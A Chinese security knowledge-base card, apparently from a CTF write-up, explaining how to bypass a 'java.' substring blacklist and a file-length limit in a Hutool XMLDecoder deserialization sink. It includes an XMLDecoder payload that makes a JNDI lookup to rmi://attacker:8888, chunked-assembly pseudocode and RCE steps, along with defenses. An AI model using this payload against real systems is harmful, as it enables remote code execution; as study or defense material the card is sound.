---
id: web-java-deserialization-hutool-xmldecoder-java-dot-blacklist-jndi-length-bypass
title: Hutool XMLDecoder 双重限制绕过：contains("java.") 黑名单改走 javax.naming + JNDI，长度上限用改密 replace 分片拼接
type: scenario
domain: web
path: web/java/deserialization
technique: hutool-xmldecoder-java-dot-blacklist-jndi-length-replace-bypass
tags:
- java
- hutool
- xmldecoder
- deserialization
- blacklist-bypass
- jndi
- rmi
- jrmp
- length-limit
- replace
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1141
  verified_at: '2026-12-13T09:59:41+08:00'
  notes: 已对照原文与5张截图核对：hutool-all-5.8.11 依赖、contains(java./springframework./hutool.) 黑名单、maxLength 取自 AAAAAA.xml、注册/改密/删除用户代码、javax.naming.InitialContext lookups 与 JNDI/JRMP 链均一致；修正长度绕过段机制：固定用户名注册+del 后 JSESSION 不失效提供任意 oldPass，replace 分片拼接与 XML 注释压缩按原文 exp 重写；卡片无赛事名与 flag
url: /docs/web/java/deserialization/web-java-deserialization-hutool-xmldecoder-java-dot-blacklist-jndi-length-bypass/
draft: false
kb_aliases:
- Hutool readObjectFromXml RCE
- XmlUtil.readObjectFromXml 反序列化
- XMLDecoder java. 黑名单绕过
- javax.naming.InitialContext 绕过
- 改密 replace 拼接 XML
- XML 长度限制绕过
---

## 一句话结论

应用把用户生成的 XML 交给 Hutool `XmlUtil.readObjectFromXml`（底层 `java.beans.XMLDecoder.readObject`），并加了两道防护：内容子串黑名单 `!content.contains("java.")` 等和“文件长度不超过首个用户 `AAAAAA.xml` 的 `maxLength`”。前者可用 `javax.naming.InitialContext` 绕过——类名含 `java` 但不含 `java.`，其 `lookup("rmi://...")` 把利用转移到 JNDI/JRMP；后者利用「注册把 1~10 字符口令写进固定用户名 XML + `/del` 删除用户文件后 JSESSION 仍有效」制造任意旧口令的改密原语：`changePassword` 对同一用户文件执行 `content.replace(oldPass,newPass)`，用旧会话持有的口令把模板固定串替换成 payload 片段（newPass 末尾带 `_____` 占位符供下一轮替换），即可在始终不超 `maxLength` 的前提下逐段拼出完整恶意 XML，再用 XML 注释压缩非 payload 部分。

## 原理

- **可执行 XML 的 sink**：`XMLDecoder` 按 `<object class="X">` 实例化类、`<array class="T" length="n">` 构造数组、`<void method="m">` 反射调用方法、`<void property="p">` 设置属性。`XmlUtil.readObjectFromXml` 只是 Hutool 的封装，等价于 `new XMLDecoder(input).readObject()`；因此拿到可控 XML 就等于可控对象构造与方法调用。
- **黑名单为什么失效**：`readUser` 只做了 `checkSyntax`（禁用 DOCTYPE，防 XXE）和 `!content.contains("java.") && !content.contains("springframework.") && !content.contains("hutool.")`。`javax.naming.InitialContext` 的字符串是 `java` + `x`，不出现 `java.` 子串，直接通过；随后 `<void method="lookup"><string>rmi://attacker/a</string></void>` 触发对该地址的 JNDI 查找，RMI/JRMP 服务端返回序列化对象，本地反序列化即进入 gadget 链（如 Jackson/Spring `TemplatesImpl` 触发链），完全绕开 XML 层的类名黑名单。
- **长度限制从哪来**：`maxLength` 在类加载时取 `/user/AAAAAA.xml`（首个用户文件）的长度，所有用户文件都要求 `length <= maxLength`；注册接口又把 username/password 限制为 1~6 / 3~10 个可打印字符，看起来很难放进一条长的 XML。
- **replace 成为“重写器”**：`changePassword` 直接执行 `FileUtil.writeString(FileUtil.readString(userFile).replace(oldPass, newPass), userFile)`，其中 `username` 取自会话、`oldPass` 也来自会话中的 `User` 对象、`newPass` 来自请求。`/del` 删除用户文件时并不失效 JSESSION（原文特别指出删除路由没有删会话），旧会话仍持有登录时的 `User`（含登录口令），于是攻击者可对“重新注册出来的同名文件”执行任意 `replace(任意旧口令, 新片段)`：注册时把 1~10 字符口令写进 XML，登录后删除文件，再重新注册同名账号，用旧会话把模板中的口令替换为首个 payload 片段并以 `_____` 收尾，之后用持有 `_____` 口令的会话反复替换该占位符逐段追加；同时用其它旧会话把 `class=…`、`void property=…`、`string`、`object` 等模板固定串替换成最短填充。每次写回后文件长度仍不超过 `maxLength`，但内容逐步逼近完整恶意 XML。最后用 `--><java>...<!--` 之类的注释把模板无关部分压到最短（例如把每个标签间的填充统一缩短为 3 字符），即可把 237 字节左右的恶意 XML 逐段拼出来。
- **为什么可行**：过滤器检查的是“当前文件内容”，拼接发生在多次请求之间；`replace` 是子串级、全文件范围的重写，等价于给攻击者一个受限写原语。XML 解析器不关心注释与填充，最终解析到的语义仍是完整的恶意对象图。
- **边界**：需要能注册/登录、调用改密与删除用户接口，且删除用户后会话不失效（旧会话仍持有登录时的 `User`，可作为任意旧口令来源）；注册字段 1~6 / 3~10 字符的长度限制反而提供了可控的 oldPass/newPass 取值；`maxLength` 取决于首个用户文件长度，若可先缩短使上限更小或首个用户可控则更有利；JNDI RMI 需要服务端能出网/可达 RMI 服务，且 classpath 上存在可用 gadget（本例有 Jackson/Spring 依赖）；高版本 JDK 对 JNDI 远程 codebase 有限制，但 JRMP 回连本地 gadget 的路径仍可能成立。

## 触发条件

- 应用提供 XML 反序列化入口（Hutool `XmlUtil.readObjectFromXml`/`XMLDecoder`），且 XML 内容可由用户间接控制（注册/改密等写文件功能）。
- 黑名单只做 `contains` 子串匹配，未对 `javax.naming`、JNDI、RMI 等做限制。
- 有可利用的“分次写自己文件”的功能（本例为 `String.replace` 式改密）和合法的 XML 注释/填充空间。
- 服务端 classpath 有可用的反序列化 gadget，且能访问攻击者的 RMI/JRMP 服务。

## 利用步骤

1. 注册账号并登录，观察用户 XML 模板与 `maxLength`（首个用户文件长度）。
2. 构造最小恶意 XML：`<java><object class="javax.naming.InitialContext"><void method="lookup"><string>rmi://attacker/a</string></void></object></java>`，用 `-->`/`<!--` 包住模板其余部分。
3. 起 RMI/JRMP 服务（如 ysoserial 的 `JRMPListener`），返回可执行的 gadget 链（Jackson/Spring `TemplatesImpl` 等；必要时移除 `BaseJsonNode.writeReplace` 并用 `JdkDynamicAopProxy` 代理稳定触发）。
4. 把恶意 XML 与模板固定串拆成不超过 10 字符的片段：每次以固定用户名注册（口令=片段）并登录，随后 `/del` 删除用户文件但保留会话，得到一批携带不同旧口令的旧会话。
5. 重新注册同名账号并登录，用其会话把模板口令替换为 payload 首片 + `_____`；再用持有 `_____` 口令的旧会话反复 `replace('_____', 下一片+'_____')` 逐段拼接，并用其它旧会话把 `class=…`/`void property=…`/`string`/`object` 等模板固定串替换成最短填充；每步保证长度 ≤ `maxLength`。
6. 用 XML 注释把非 payload 部分压到最短，得到最终 ≤ `maxLength` 的可执行 XML。
7. 触发 `readUser`（登录读取用户文件）→ `XMLDecoder` 解析 → JNDI lookup → RMI 返回 gadget → 命令执行。

## PoC

```text
<!-- 最小 XMLDecoder payload（javax.naming 不含 "java."） -->
<java><object class="javax.naming.InitialContext">
  <void method="lookup"><string>rmi://attacker:8888/a</string></void>
</object></java>

<!-- 放进模板时用注释包住原文 -->
--><java><object class="javax.naming.InitialContext"><void method="lookup"><string>rmi://attacker:8888/a</string></void></object></java><!--
```

```python
# 分片拼接思路（伪代码；用户名固定为 F）
payload = '--><java><object class="javax.naming.InitialContext">...<!--'
# 1) 生成一批旧会话：注册 F/片段 → 登录 → 删除用户文件（会话仍持有 User.password=片段）
for chunk in chunks(payload) + template_fixed_strings:
    register(username='F', password=chunk)
    sessions[chunk] = login(username='F', password=chunk)
    delete_user(sessions[chunk])
# 2) 重建同名账号，用会话(haha) 把 'haha' 替换为 payload 首片 + '_____'
register(username='F', password='haha'); login(username='F', password='haha')
edit_pass(session='haha', new=payload[0] + '_____')
# 3) 用持有 '_____' 口令的旧会话反复追加后续片段
for piece in payload[1:]:
    edit_pass(session='_____', new=piece + '_____')
# 4) 用其它旧会话把模板固定串替换成 '111' 等最短填充，并用注释包住模板
```

## 变体与关联

- [[web-java-deserialization-xmldecoder-server-built-xml-processbuilder]]、[[web-java-deserialization-xmldecoder-hodoku-hsol-puzzle-rce]]：XMLDecoder 的 `<object>/<void>/<array>` 语义与直接 ProcessBuilder 利用；本卡的重点是“黑名单 + 长度限制”的双重绕过。
- [[web-java-rce-nashorn-java-type-blacklist-file-read]]：同为 Java 类型名黑名单（只按 `java.` 等子串判断）被非标准包名/反射绕过的思路，可对照。
- [[web-java-expression-ognl-expression-maxlength-apply-bypass]]：表达式的长度限制绕过；本卡是文件长度限制 + replace 分片拼接。
- 变体：黑名单若扩到 `javax.`/`naming`/`ldap`，可考虑类名拼接、反射、其他可执行 XML 语义；长度限制也可用压缩/多重编码/分段属性设置绕过；JNDI 不可出网时改用本地 XMLDecoder 对象链（需绕过进程/类名黑名单）。

## 检测与防御

- 不解析用户可控 XML：改用 SAX/JAXB 等只做数据绑定的解析器；XMLDecoder 本质是代码执行，加黑名单不可靠（`javax.naming`、拼接类名、别名等都可能绕过）。
- 存储层修复：用户数据不要与可执行格式混用；用户文件长度校验应以“注册字段长度”而非文件长度为准，改密接口禁止全文件 `replace`（改为结构化更新）。
- 运行时：限制 JNDI 出网/RMI 反序列化（JDK 版本与 `com.sun.jndi.*` 策略）、监控 `InitialContext.lookup` 到外部地址；对 `XmlUtil.readObjectFromXml`/`XMLDecoder` 的调用做代码审计与 RASP 拦截。
- 检测：同源 IP 短时间批量注册/改密、用户 XML 内容出现 `javax.naming`、`lookup`、`rmi://`、异常注释结构，应告警并隔离。
